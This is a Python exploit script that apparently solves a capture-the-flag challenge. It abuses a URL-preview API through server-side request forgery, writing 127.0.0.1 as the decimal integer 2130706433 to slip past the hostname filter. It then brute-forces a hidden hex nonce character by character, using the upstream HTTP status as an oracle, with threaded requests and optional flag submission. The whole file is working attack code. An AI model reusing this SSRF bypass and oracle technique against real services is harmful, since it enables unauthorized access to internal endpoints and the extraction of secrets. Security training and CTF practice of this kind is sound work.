#!/usr/bin/env python3
"""Use the URL-preview status oracle to recover the internal flag nonce."""

from __future__ import annotations

import argparse
from concurrent.futures import ThreadPoolExecutor, as_completed
import os

import requests


APP = "https://pointeroverflowctf.com/challenges/the-logic-inside/_app/api/preview"
ALPHABET = "0123456789abcdef"


def probe(platform_session: str, prefix: str) -> str | None:
    # 2130706433 is the single-integer IPv4 representation of 127.0.0.1.
    # The hostname policy misses it, while the URL client resolves it locally.
    target = f"http://2130706433:9001/flag?guess={prefix}"
    response = requests.post(
        APP,
        headers={"Cookie": f"session={platform_session}"},
        json={"url": target},
        timeout=20,
    )
    response.raise_for_status()
    answer = response.json()
    return prefix if answer.get("upstream_status") == 200 else None


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument(
        "--session",
        default=os.environ.get("POCTF_SESSION"),
        help="platform session cookie value (or set POCTF_SESSION)",
    )
    parser.add_argument("--submit", action="store_true", help="submit the recovered nonce")
    parser.add_argument(
        "--prefix", default="", help="known hexadecimal prefix; useful when resuming"
    )
    args = parser.parse_args()
    if not args.session:
        parser.error("supply --session or POCTF_SESSION")

    nonce = args.prefix.lower()
    if len(nonce) > 16 or any(char not in ALPHABET for char in nonce):
        parser.error("--prefix must contain at most 16 hexadecimal characters")
    for _ in range(len(nonce), 16):
        candidates = [nonce + digit for digit in ALPHABET]
        with ThreadPoolExecutor(max_workers=len(candidates)) as pool:
            futures = {pool.submit(probe, args.session, candidate): candidate for candidate in candidates}
            found = []
            for future in as_completed(futures):
                result = future.result()
                if result:
                    found.append(result)
        if len(found) != 1:
            raise RuntimeError(f"expected one matching next nibble, got {found!r}")
        nonce = found[0]
        print(f"[+] Recovered prefix: {nonce}")

    flag = f"POCTF{{{nonce}}}"
    if args.submit:
        submitted = requests.post(
            "https://pointeroverflowctf.com/challenges/the-logic-inside/submit",
            headers={"Cookie": f"session={args.session}"},
            json={"flag": nonce},
            timeout=20,
        )
        submitted.raise_for_status()
        result = submitted.json()
        if not result.get("correct"):
            raise RuntimeError(f"submission rejected: {result}")
        print(f"[+] Platform: {result.get('message')}")
    print(f"[+] FLAG: {flag}")


if __name__ == "__main__":
    main()
